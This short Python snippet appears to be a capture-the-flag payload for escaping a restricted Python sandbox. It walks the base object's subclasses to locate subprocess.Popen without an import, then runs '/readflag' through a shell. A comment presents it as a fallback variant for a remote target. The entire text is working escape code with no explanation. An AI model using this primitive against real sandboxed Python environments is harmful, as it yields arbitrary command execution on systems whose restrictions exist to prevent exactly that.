# Variant: same primitive, shell=True (in case argv exec of /readflag fails remotely).
P = [k for k in type(1).mro()[-1].__subclasses__() if 'subprocess.Popen' in str(k)][0]
P('/readflag', shell=True).wait()
